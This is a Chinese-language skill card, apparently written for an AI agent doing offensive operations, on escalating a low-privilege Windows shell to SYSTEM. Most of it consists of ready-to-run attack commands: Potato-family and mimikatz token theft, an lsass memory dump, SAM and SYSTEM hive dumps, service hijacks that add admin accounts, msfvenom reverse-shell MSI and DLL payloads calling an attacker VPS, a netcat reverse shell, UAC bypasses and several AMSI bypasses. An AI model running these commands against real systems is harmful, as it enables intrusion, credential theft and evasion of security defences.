---
name: windows-lpe
aliases: ["拿到iis低权shell怎么提", "土豆提权还能用吗", "服务账号想变system", "有SeDebug特权怎么用", "medium完整性怎么往上提"]
description: >-
  拿到低权 Windows shell（IIS AppPool / Network Service / MSSQL 服务账号 / 普通域用户 / 免杀马回连的 medium IL），
  要把它变成 `nt authority\system` 时用。触发：`whoami /priv` 见 `SeImpersonatePrivilege`、
  `SeBackupPrivilege`、`SeDebugPrivilege`、`SeRestorePrivilege`；`whoami /groups` 有 `Mandatory Label\Medium`；
  `wmic service get pathname` 出现带空格且无引号的路径；`AlwaysInstallElevated` 两处都是 `0x1`；
  `icacls C:\Windows\System32\config\SAM` 出现 `BUILTIN\Users:(I)(RX)`。
  产出：一条 SYSTEM 的可复现路径（特权/配置/CVE + 命令 + 判据回显 + 还原命令），或一条写清"无提权面"的排除清单。
group: lpe
chain_stage: ⑪ 拿权后·提权
absorbed:
  - windows-privilege-escalation（特权→路径映射 / 服务配置 / DLL 劫持 / UAC 绕过）
  - post-exploit-windows（Phase 2 提权决策树 / 30 秒七项检查）
  - Potato 家族（JuicyPotato → RoguePotato → PrintSpoofer → GodPotato 版本矩阵）
  - offensive-windows-privesc（服务 ACL 与 SeManageVolume 面）
version: 1.0.0
---

# Windows 本地提权（低权 → SYSTEM）

## 一、触发信号

- 身份不是 SYSTEM/管理员：`whoami` 回 `iis apppool\defaultapppool`、`nt authority\network service`、`nt service\mssql$sqlexpress`、`域\zhangsan`。
- `whoami /priv` 命中 `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` / `SeBackupPrivilege` / `SeRestorePrivilege` / `SeTakeOwnershipPrivilege` / `SeDebugPrivilege` / `SeLoadDriverPrivilege` / `SeManageVolumePrivilege`。
- `whoami /groups | findstr /i "Mandatory Label"` 回 `Medium Mandatory Level` 或 `High`（后者说明已在管理员组，只是被 UAC 裁，走 §3.6）。
- `wmic service get name,pathname,startmode` 输出里有 `C:\Program Files\Xxx Yyy\svc.exe` 这种带空格无引号的自启服务。
- `reg query ...\Installer /v AlwaysInstallElevated` 在 HKCU 与 HKLM **两处**都回 `0x1`。
- `icacls C:\Windows\System32\config\SAM` 出现 `BUILTIN\Users:(I)(RX)`（HiveNightmare，Win10 1809–21H1）。
- 反向信号（别在这耗）：`whoami /priv` 里连 `SeImpersonatePrivilege` 都没有 → Potato 全系无效，直接走服务面/注册表/补丁面。

## 二、判据

| 级别 | 门槛（两条都要满足才算这一档） | 记什么 |
|---|---|---|
| `confirmed` | ① **新起进程**（不是当前 shell 里 `echo` 出来的字）`whoami` 回 `nt authority\system`；② 该上下文有做 SYSTEM 才能做的事的实证：`reg save HKLM\SAM C:\Windows\Temp\s.hiv` 成功且文件非空，或 `whoami /groups` 出现 `S-1-16-16384` | 特权/配置项 + 命令 + 两条回显 + 还原命令 |
| `unverified` | 条件成立但没到 SYSTEM：特权在、PoC 无报错退出但 `whoami` 未变；MSI 装完无回连；UAC 绕过起了进程但 `whoami /groups` 仍 `Medium`；改完服务没重启 | 只进台账，不进战果 |
| `hint` | 只有线索未执行：`systeminfo` 版本落在 CVE 区间但补丁状态未核；`icacls` 显示可疑 `(F)` 但没试写；服务路径可疑但 `icacls` 没查 | 记线索 + 缺哪一步 |
| `false-positive` | 看着能提、实际打不通：`SeImpersonatePrivilege` 在但 spooler 已停（PrintSpoofer 报 `CoGetInstanceFromIStorage failed`）；未加引号路径的父目录 `icacls` 只有 `(RX)`；`AlwaysInstallElevated` 只有 HKCU=1（必须两处都 1）；服务 ACL 有 `SERVICE_CHANGE_CONFIG` 但目标是 PPL 受保护服务（`sc config` 回 `Access is denied`）；UAC 劫持键写成功但 `AppInfo` 服务被停 | 写清排除理由 |

硬门槛：**必须是新进程的身份回显**。当前 shell 里 `whoami` 没变，一律按 `unverified` 记。

## 三、命令

### 3.1 基线（30 秒，全部落地留证）

```cmd
whoami /all
whoami /priv
whoami /groups | findstr /i "Mandatory Label"
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type" /C:"Hotfix(s)"
wmic qfe list brief /format:table
powershell -c "Get-CimInstance Win32_QuickFixEngineering | Select-Object HotFixID,InstalledOn"
powershell -c "(Get-CimInstance Win32_OperatingSystem).BuildNumber"
```

`wmic` 被移除的机器（Win11 24H2 / Server 2022 精简）直接用 `powershell -c "Get-CimInstance Win32_Service | ..."` 替代，别据此判"没有服务"。

### 3.2 `whoami /priv` → 利用映射（先看这张表再动工具）

| 特权 | 命中即走 | 打法 | 前提 / 坑 |
|---|---|---|---|
| `SeImpersonatePrivilege` | IIS/MSSQL/服务账号最常见 | `GodPotato -cmd "cmd /c whoami"`（Win8–2022 通吃）；Server 2019 以下也可 `PrintSpoofer -i -c cmd`（需 `sc query spooler` 为 RUNNING） | 需要能创建命名管道；spooler 停则 PrintSpoofer 失败，换 GodPotato |
| `SeAssignPrimaryTokenPrivilege` | 常与上一条并存 | JuicyPotato（Win7/2008R2/2016，需 CLSID）/ RoguePotato（需攻击机 135 转发）/ SweetPotato | 2019+ 无可用 CLSID，报 `COM → 0x800705B4` 就是这条到期 |
| `SeDebugPrivilege` | 管理员组 | `mimikatz "privilege::debug" "token::elevate"`；`rundll32 comsvcs.dll, MiniDump <lsass_pid> C:\Windows\Temp\l.dmp full` | 不在管理员组打不开 SYSTEM 进程（`ERROR kuhl_m_token_elevate`） |
| `SeBackupPrivilege` | 备份服务账号 | `reg save HKLM\SAM C:\Windows\Temp\s.hiv`、`reg save HKLM\SYSTEM C:\Windows\Temp\y.hiv`、`robocopy /b C:\Windows\System32\config C:\Temp\cfg` | 只读文件；拿 hash 后离线解，不解就用 PtH |
| `SeRestorePrivilege` | 恢复代理账号 | 任意路径写：替换 `utilman.exe`/服务二进制/DLL 落 `System32` | 写要有对应目录权限，特权只解 ACL 检查 |
| `SeTakeOwnershipPrivilege` | — | `takeown /f <file> /a` + `icacls <file> /grant *S-1-5-32-544:F` | 拿到所有权后再改服务/文件 |
| `SeLoadDriverPrivilege` | 少见但致命 | 加载有漏洞驱动（`Capcom.sys`/`dbutil_2_3.sys`）→ 内核态关保护 → 任意写 | 需 `sc create` 权限，签名校验要关或选已签的白驱动 |
| `SeManageVolumePrivilege` | 备份/运维机 | 用 `SetFileValidData` 语义写任意卷路径，落 DLL 到 `System32\wbem` 做劫持 | 只有写原语，还要一个高权进程加载该 DLL |

```cmd
sc query spooler | findstr STATE
PrintSpoofer.exe -i -c cmd
GodPotato.exe -cmd "cmd /c whoami & reg save HKLM\SAM C:\Windows\Temp\s.hiv"
JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c whoami" -t * -c {F7FD3FD6-9994-452D-8DA7-9A8FD87AEEF4}
mimikatz.exe "privilege::debug" "token::list" "token::elevate" "exit"
powershell -c "[Security.Principal.WindowsIdentity]::GetCurrent().Name"
```

判据：新窗口 `whoami` 回 `nt authority\system`，且 `C:\Windows\Temp\s.hiv` 大小 > 0。

### 3.3 服务面：未加引号路径 + 服务 ACL

```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
powershell -c "Get-CimInstance Win32_Service | ?{$_.PathName -notmatch '^\"' -and $_.PathName -match ' '} | select Name,PathName,StartMode,State"
icacls "C:\Program Files\My App"
accesschk.exe -accepteula -uwcqv "Everyone" *
accesschk.exe -accepteula -uwcqv "%USERNAME%" *
accesschk.exe -accepteula -uwdqs "C:\Program Files" > C:\Windows\Temp\acl.txt
sc qc <SVC>
copy \\<COLLAB>\share\payload.exe "C:\Program.exe"        REM 路径 C:\Program Files\My App\svc.exe 的前缀
sc stop <SVC> & sc start <SVC>
sc config <SVC> binpath= "cmd /c net localgroup administrators <USER> /add" & sc stop <SVC> & sc start <SVC>
```

判据：`sc qc` 的 `BINARY_PATH_NAME` 无引号且含空格；`icacls` 在**某个前缀目录**上给出我们的 `(F)`/`(M)`/`(W)`；`accesschk` 回 `SERVICE_CHANGE_CONFIG` 或 `SERVICE_ALL_ACCESS`。生效后 `net localgroup administrators` 里有 `<USER>`。

### 3.4 AlwaysInstallElevated

```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<VPS> LPORT=4444 -f msi -o e.msi   REM 攻击机生成
copy \\<COLLAB>\share\e.msi C:\Windows\Temp\e.msi
msiexec /quiet /qn /i C:\Windows\Temp\e.msi
```

判据：两处都回 `0x1`；回连 shell 里 `whoami` = `nt authority\system`。只 HKCU=1 一律按 false-positive。

### 3.5 UAC 绕过（管理员组但不是 High IL）

```cmd
whoami /groups | findstr /i "Label"
reg add HKCU\Software\Classes\ms-settings\shell\open\command /v DelegateExecute /t REG_SZ /d "" /f
reg add HKCU\Software\Classes\ms-settings\shell\open\command /ve /t REG_SZ /d "cmd /c start cmd.exe" /f
start C:\Windows\System32\fodhelper.exe
reg delete HKCU\Software\Classes\ms-settings /f
uacme.exe 61 C:\Windows\Temp\payload.exe     REM 备选：UACME 编号按 build 选
```

判据：新 cmd 里 `whoami /groups | findstr 16384` 回 `High Mandatory Level`（不是 System，仅免 UAC）。

### 3.6 补丁面（最后打，先算清崩机代价）

```cmd
systeminfo | findstr /C:"Hotfix(s)"
icacls C:\Windows\System32\config\SAM
powershell -c "Get-HotFix -Id KB5004945 -ErrorAction SilentlyContinue"
python3 CVE-2021-1675.py <DOMAIN>/<USER>:<PASS>@<TARGET> '\\<VPS>\share\p.dll'   REM 远程版 PrintNightmare（已有凭据时）
```

| CVE | 影响面 | 前置条件 |
|---|---|---|
| CVE-2021-34527 PrintNightmare | Win7–Server 2019，Spooler 在跑 | 直接 SYSTEM/RCE |
| CVE-2021-36934 HiveNightmare | Win10 1809–21H1 | `icacls SAM` 回 `BUILTIN\Users:(I)(RX)` 即可复制 |
| CVE-2021-1732 | Win10 20H2 / Server 2019 | 需 build 匹配，PoC 有崩机率 |
| CVE-2023-28252 CLFS | Win10/11/Server 2022 | 提权稳定度较高，需驱动可加载 |
| CVE-2024-21338 appid.sys | Win10/11 | 需已知偏移，适合练手不适合赶时间 |

### 补充：1. 快速侦察（自动化脚本，先跑一遍再手查）

```powershell
# 当前权限与补丁面（与 §3.1 同一批，脚本只是省手敲）
whoami /priv; systeminfo
# WinPEAS（覆盖面最广，输出长，先落文件再筛）
.\winPEAS.exe > C:\Windows\Temp\peas.txt 2>&1; Select-String -Path C:\Windows\Temp\peas.txt -Pattern 'SeImpersonate|Unquoted|AlwaysInstall|Modifiable'
# PowerUp（PowerSploit）
. .\PowerUp.ps1; Invoke-AllChecks
# PrivescCheck（比 PowerUp 细，含服务 ACL 与注册表权限）
. .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended
```

### 补充：2. Potato 家族细分（按 OS 版本 + 补丁选型，别一把梭）

适用前提：`whoami /priv` 有 `SeImpersonatePrivilege` 或 `SeAssignPrimaryTokenPrivilege`（IIS / MSSQL / WebShell 最常见）。

| 工具 | 适用版本 | 命令 | 备注 |
|---|---|---|---|
| PrintSpoofer | Win10 / Server 2019+ | `.\PrintSpoofer.exe -i -c cmd` / `-c "powershell -ep bypass"` / `-c "cmd /c \\<COLLAB>\share\nc.exe -e cmd <VPS> 4444"` | 依赖 Spooler 在跑；Server 2022 该原语已修 |
| GodPotato | Win8 – Server 2022 通吃 | `.\GodPotato.exe -cmd "cmd /c whoami"`；`-cmd "cmd /c net user <USER> <PASS> /add && net localgroup administrators <USER> /add"`；`-cmd "powershell -ep bypass -enc <BASE64>"` | 走 DCOM IStorage，不依赖 Spooler，优先 |
| JuicyPotato | Win7 / 2008R2 / 2016 及以下 | `.\JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c net user <USER> <PASS> /add" -t * -c {CLSID}` | 必须给该 build 可用的 CLSID（如 Win10 `{F7FD3FD6-9994-452D-8DA7-9A8FD87AEEF4}`）；2019+ 无可用 CLSID |
| RoguePotato | 需攻击机 135 转发 | 攻击机 `socat tcp-listen:135,reuseaddr,fork tcp:<TARGET>:9999`；目标 `.\RoguePotato.exe -r <VPS> -e "cmd /c whoami > C:\Temp\whoami.txt" -l 9999` | 仅当 135 可回连时用，噪声大 |

判据统一：新起进程的 `whoami` = `nt authority\system`（在当前 shell 里打印出来的字不算）。

### 补充：3. UAC 绕过（管理员组但不是 High IL）

```powershell
# ① fodhelper（Win10，无需文件落地）
New-Item -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" -Name "DelegateExecute" -Value "" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" -Name "(Default)" -Value "cmd /c start cmd.exe" -Force
Start-Process "C:\Windows\System32\fodhelper.exe"
Remove-Item "HKCU:\Software\Classes\ms-settings\" -Recurse -Force          # 清理

# ② eventvwr（mscfile 劫持，Win7–Win10 早期版本有效）
$regPath = "HKCU:\Software\Classes\mscfile\shell\open\command"
New-Item -Path $regPath -Force
Set-ItemProperty -Path $regPath -Name "(Default)" -Value "cmd.exe /c whoami > C:\Temp\out.txt"
Start-Process "eventvwr.exe"; Start-Sleep -s 3
Remove-Item "HKCU:\Software\Classes\mscfile\" -Recurse -Force

# ③ UACME（60+ 种方法，编号按 build 选）
akagi64.exe 61 C:\Temp\payload.exe
```

判据：新窗口 `whoami /groups | findstr 16384` 回 `High Mandatory Level`（只是免 UAC，不是 SYSTEM）。`AppInfo` 服务被停时以上全废。

### 补充：4. 服务配置错误（PowerUp 一键 + 服务 EXE 替换）

```powershell
# 找可写的自启服务二进制
Get-WmiObject Win32_Service | Where-Object {$_.StartMode -eq 'Auto'} | Select-Object Name, PathName
Invoke-ServiceAbuse -Name 'VulnerableService'          # PowerUp：自动生成 binpath 复写命令

# 手工：直接替换服务 EXE（先备份原 exe，见 §六）
copy /y C:\Temp\nc.exe "C:\Program Files\Vulnerable\service.exe"
sc stop VulnerableService; sc start VulnerableService

# 或改服务执行路径
sc config VulnerableService binpath= "cmd /c net user <USER> <PASS> /add"
sc stop VulnerableService && sc start VulnerableService
```

### 补充：5. Token 窃取（mimikatz / Incognito）

```powershell
.\mimikatz.exe "privilege::debug" "token::elevate" "token::list" "exit"     # 列可用 token
.\mimikatz.exe "privilege::debug" "token::elevate" "exit"                   # 窃取 SYSTEM token，当前进程转 SYSTEM
# Metasploit 路线（已有 meterpreter 时）
# meterpreter > load incognito
# meterpreter > list_tokens -u
# meterpreter > impersonate_token "NT AUTHORITY\\SYSTEM"
```

### 补充：6. DLL 劫持（ProcMon 定位 + 载荷生成）

```powershell
# ① 定位：Process Monitor 过滤 Result 含 NAME NOT FOUND 且 Path 以 .dll 结尾
# ② 确认该目录对当前身份可写：icacls "<DIR>"
# ③ 生成同名恶意 DLL 放到可写的高优先级搜索路径
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<VPS> LPORT=4444 -f dll > evil.dll
```

最小 C 版 DLL（不依赖 msfvenom，编译体积小、特征少）：

```c
#include <windows.h>
#include <stdlib.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID p) {
    if (r == DLL_PROCESS_ATTACH) system("cmd /c net user <USER> <PASS> /add & net localgroup administrators <USER> /add");
    return TRUE;
}
```

判据：触发该 DLL 加载的进程以 SYSTEM 起后再看 `net localgroup administrators`；只"放进去"不算。

### 补充：8. Bypass AMSI（执行 PowerShell 攻击脚本前必做）

```powershell
# 方法一：一键关掉（最简，特征明显）
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
# 若被签名拦，拆字符串再打
$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$b=$a.GetField('amsiInitFailed','NonPublic,Static')
$b.SetValue($null,$true)

# 方法二：降级到 v2（v2 不支持 AMSI）
powershell.exe -version 2
$PSVersionTable.PSVersion

# 方法三：内存补丁 AmsiOpenSession（最稳）
$p = @"
using System; using System.Runtime.InteropServices;
public class AMSIBypass {
  [DllImport("kernel32")] public static extern IntPtr GetProcAddress(IntPtr h, string n);
  [DllImport("kernel32")] public static extern IntPtr LoadLibrary(string n);
  [DllImport("kernel32")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint f, out uint o);
  public static void Patch() {
    string lib = new string(new char[]{'a','m','s','i','.','d','l','l'});
    IntPtr h = LoadLibrary(lib); IntPtr a = GetProcAddress(h, "AmsiOpenSession");
    uint old = 0; VirtualProtect(a, (UIntPtr)6, 0x40, out old);
    byte[] patch = { 0xB8, 0xFF, 0xFF, 0xFF, 0xFF, 0xC3 };   // mov eax,-1; ret
    Marshal.Copy(patch, 0, a, patch.Length); VirtualProtect(a, (UIntPtr)6, old, out old);
  }
}
"@
Add-Type $p; [AMSIBypass]::Patch()
```

验证：敲 `'amsicontext'`，无报错 = 已绕过。选择口径：交互式快绕过用方法一；存在 PS v2 用方法二；要稳定、脚本化用方法三；已是管理员可 `Set-MpPreference -DisableRealtimeMonitoring $true`（同时关掉 Defender 实时面，噪声最大）。

### 补充：服务型 / 工具型软件提权（研究 PoC，落地前核版本）

拿到低权 shell 后先枚举远控 / 系统工具类软件——它们普遍是 **SYSTEM 服务 + 命名管道 + COM `IMPERSONATE`**：

| 目标软件 | 攻击面 | 要点 |
|---|---|---|
| AnyDesk | 打印机 COM 冒充 → SYSTEM | SYSTEM 服务接口缺调用者校验 → COM 冒充提权 |
| System Informer | 可信主机服务（phsvc）LPE | "受信任"≠"是自己人"：服务/驱动接口未校验调用者身份的通用形态 |

类级规律（比具体 PoC 更耐用）：SYSTEM 服务调用你传进来的对象/路径/句柄时先问三句——**调用者身份验了吗？该来源绝对可信吗？能不能换成我控的？** 提权后同族转 `windows-persistence`。

### 补充：快速决策树

```text
whoami /priv
 ├─ SeImpersonatePrivilege      → GodPotato（首选）/ PrintSpoofer / JuicyPotato（按 build）
 ├─ SeDebugPrivilege            → mimikatz token::elevate（或 comsvcs MiniDump 打 lsass）
 ├─ SeBackupPrivilege           → reg save SAM/SYSTEM、robocopy /b 取 NTDS.dit
 ├─ SeRestorePrivilege / SeTakeOwnership → 任意路径写 + takeown/icacls
 └─ 无可用特权 →
     ├─ 在管理员组（High 未提）→ UAC 绕过（fodhelper / eventvwr / UACME）
     ├─ AlwaysInstallElevated 两处=1 → 恶意 MSI
     ├─ 服务弱权限 / 未加引号路径   → PowerUp Invoke-AllChecks + §3.3
     ├─ DLL 搜索顺序可写          → ProcMon 定位 + 同名 DLL
     └─ 补丁缺失                 → 内核 CVE（先核 KB，再算崩机代价）
```

### 补充：7. 常见 Windows 内核 / 组件 CVE 清单（旧版追加表）

| CVE | 影响版本 | 类型与要点 |
|---|---|---|
| CVE-2021-1675 / CVE-2021-34527 | Win7–Server 2019（Spooler 在跑） | PrintNightmare，本地 SYSTEM 或远程 RCE（远程版 `python3 CVE-2021-1675.py <DOM>/<USER>:<PASS>@<TARGET> '\\<VPS>\share\p.dll'`） |
| CVE-2019-1388 | Win7 / Server 2008 | UAC 对话框提权：证书链查看器以高权起进程 → `cmd` 落到 High |
| CVE-2020-0787 | Win7 – Win10 1903 | BITS 服务符号链接/文件操作提权，PoC 稳定但需可写目录 |
| CVE-2016-0099 | Win7 – Server 2012 R2 | 二次登录服务（Secondary Logon）提权 |
| CVE-2021-36934 | Win10 1809–21H1 | HiveNightmare：`BUILTIN\Users:(I)(RX)` 时直读 SAM/SYSTEM/SECURITY |
| CVE-2021-1732 | Win10 20H2 / Server 2019 | win32k 提权，build 必须匹配，PoC 有崩机率 |
| CVE-2023-28252 | Win10/11 / Server 2022 | CLFS 提权，稳定度较高，需驱动可加载 |
| CVE-2024-21338 | Win10/11 | appid.sys，需已知偏移，练手向 |

```bash
# 本库检测脚本（远程核补丁面）
python3 tools/ops/windows_lpe_checker.py --target <IP> --user <USER> --pass <PASS>
```

内核 CVE 一律最后打：先 `wmic qfe list brief` / `Get-HotFix` 核 KB，再评估崩机代价（见 §五.10）。

### 补充：offensive-windows-privesc 的可执行细节

> 源卡 `hermes-skills/security/offensive-windows-privesc/SKILL.md`（22580 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Detection / Defender View**

```text
Windows Security Log: 4688 (process creation), 4697 (service install), 4698 (task creation), 4703 (token adjust), 7045 (new service)
Sysmon: Event 1 (process), 7 (DLL load), 8 (CreateRemoteThread), 10 (LSASS access), 13 (registry set)
PowerShell: Script Block Logging (4104), Module Logging, Transcription
```

**Credential Harvesting**

```powershell
# SAM and SYSTEM hive extraction (requires admin or backup operators group)
reg save HKLM\SAM C:\Users\<USER>\SAM
reg save HKLM\SYSTEM C:\Users\<USER>\SYSTEM
reg save HKLM\SECURITY C:\Users\<USER>\SECURITY

# Transfer to attacker machine and extract with secretsdump
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL

# Volume Shadow Copy method (if reg save fails)
wmic shadowcopy call create Volume='C:\'
vssadmin list shadows
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\Users\<USER>\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\Users\<USER>\SYSTEM
```

**Service Misconfigurations**

```powershell
# Find unquoted service paths with spaces
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows\\" | findstr /i /v '"'

# Or use PowerUp
Get-ServiceUnquoted

# Example: path is C:\Program Files\Some Service\binary.exe
# Windows tries these in order:
#   C:\Program.exe
#   C:\Program Files\Some.exe
#   C:\Program Files\Some Service\binary.exe

# If you can write to C:\Program Files\Some Service\
msfvenom -p windows/x64/shell_reverse_tcp LHOST=attacker_ip LPORT=4444 -f exe -o "C:\Program Files\Some Service\Some.exe"

# Restart the service
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| SYSTEM | dump SAM/LSASS，拿本地与域凭据 | `host-credential-harvest` |
| SYSTEM + 域内主机 | 长驻（服务/计划任务/WMI 订阅） | `windows-persistence` |
| SYSTEM + 双网卡 | 建隧道进内网 | `tunnel-c2` |
| 管理员账号（非 SYSTEM） | RDP/WinRM 直连，等同拿主机 | `lateral-movement` |
| 域管 hash | 打域控 | `ad-domain-dominance` |
| 本机 MSSQL 服务账号 | 数据库面 → OS 命令 | `db-privesc` |
| 全阴 | 翻配置文件/浏览器凭据/共享，走横向 | `host-credential-harvest`、`lateral-movement` |

## 五、常见假阴性

1. **`wmic` 报"不是内部或外部命令"就当没有服务面**：Win11 24H2 / Server 2022 已移除 WMIC，命令不存在 ≠ 服务不存在。全部改用 `Get-CimInstance Win32_Service`。
2. **在 32 位进程里看 `whoami /priv`**：WOW64 下的 cmd/PowerShell 给出的是 32 位令牌视图，特权列表与 64 位进程不一致。用 `C:\Windows\Sysnative\cmd.exe /c whoami /priv` 复核。
3. **`SeImpersonatePrivilege` 显示 `Disabled` 就判死**：`Disabled` 是默认态，进程可自行 `AdjustTokenPrivileges` 启用，Potato 工具会自动启用。判死只看它**是否根本不在列表里**。
4. **改了未加引号路径但没重启服务**：`StartMode=Auto` 且当前 RUNNING 的服务不会自己重载二进制，只 `copy` 不 `sc stop/start` 永远看不到效果，容易误判"这条路不通"。
5. **`icacls` 的 `(F)` 属于 `BUILTIN\Users` 仍写不进**：显式 `(DENY)` 优先、卷只读、或 AppLocker 拦。必须实测 `echo x > "<dir>\t.txt"` 才算可写。
6. **PrintSpoofer 失败就当 SeImpersonate 没用**：它依赖 Spooler，Server 2022 已修该原语。换 GodPotato（走 DCOM IStorage 触发），家族要按 build 选，一次失败不等于整条路死了。
7. **`msiexec /quiet` 没报错就以为装了 payload**：`/quiet` 吞错误，x86 MSI 在 x64 上、或 payload 被 Defender 拦，都会静默失败。去 `C:\Windows\Temp` 找落地文件、或在 `<VPS>` 看监听有没有回连。
8. **AMSI 拦了脚本就判"PowerShell 面打不了"**：先 `'amsicontext'` 自测有没有真被拦；被拦就上拆分字符串 / v2 降级 / 内存补丁（§三 补充 8），脚本面通常能救回来。
9. **`%System32%\wbem` 这类路径在 32 位 shell 里落错目录**：WOW64 会把 `System32` 重定向到 `SysWOW64`，DLL 看着"落下去了"但高权进程读的是另一个目录。用 `Sysnative` 或直接写全路径复核。
10. **内核 CVE 只看 `systeminfo` 版本不看补丁**：Build 落在区间但 KB 已打，执行 PoC 的代价是蓝屏。先 `wmic qfe` / `Get-HotFix` 核 KB，再决定是否上。
11. **服务型软件 PoC 版本不符就判"没有这条面"**：AnyDesk / System Informer 这类是版本敏感的，版本不对 PoC 必失败；按「调用者身份有没有验」这条类级规律换目标软件继续找，别用一次失败否掉整类。

## 六、清理与留痕

- 服务：`sc qc <SVC>` 的原 `BINARY_PATH_NAME` 事前存进证据文件；收工 `sc config <SVC> binpath= "<原值>"` + `sc stop/start`，把被替换的 exe 从备份还原。
- 前缀落地物：`del "C:\Program.exe"`、`del "C:\Program Files\My.exe"` 这类非原文件的全部删掉。
- 账号：`net user <USER> /del`；`net localgroup administrators` 复核已回到原状。
- 注册表：`reg delete HKCU\Software\Classes\ms-settings /f`（UAC 劫持键）、`reg delete ...\Installer /v AlwaysInstallElevated /f`（我们加的才删）。
- 文件：`del C:\Windows\Temp\*.exe *.msi *.dmp *.hiv`、`del C:\Windows\Temp\acl.txt`；`wevtutil` 不主动清（清日志是运维最先发现的痕迹）。
- 留痕：每步一行 `时间 | 命中项 | 命令原文 | 回显首行 | 还原命令` 写 `runs/lpe-windows.md`；截图 `whoami`+`whoami /priv`+`reg save` 成功三张。
- 别人的马：目标上常见冰蝎/哥斯拉马与别队落地的 `C:\Windows\Temp\*.exe`，标注"非我方"后不删。

## 七、与相邻卡分工

本卡只负责**把当前这台 Windows 的身份提到 SYSTEM/管理员**，并留下可复现路径。驻留交 `windows-persistence`，凭据收割交 `host-credential-harvest`，进内网交 `tunnel-c2`，域内升权交 `ad-domain-dominance`，数据库面提权交 `db-privesc`；Linux 主机走 `linux-lpe`，两卡不互抄命令。
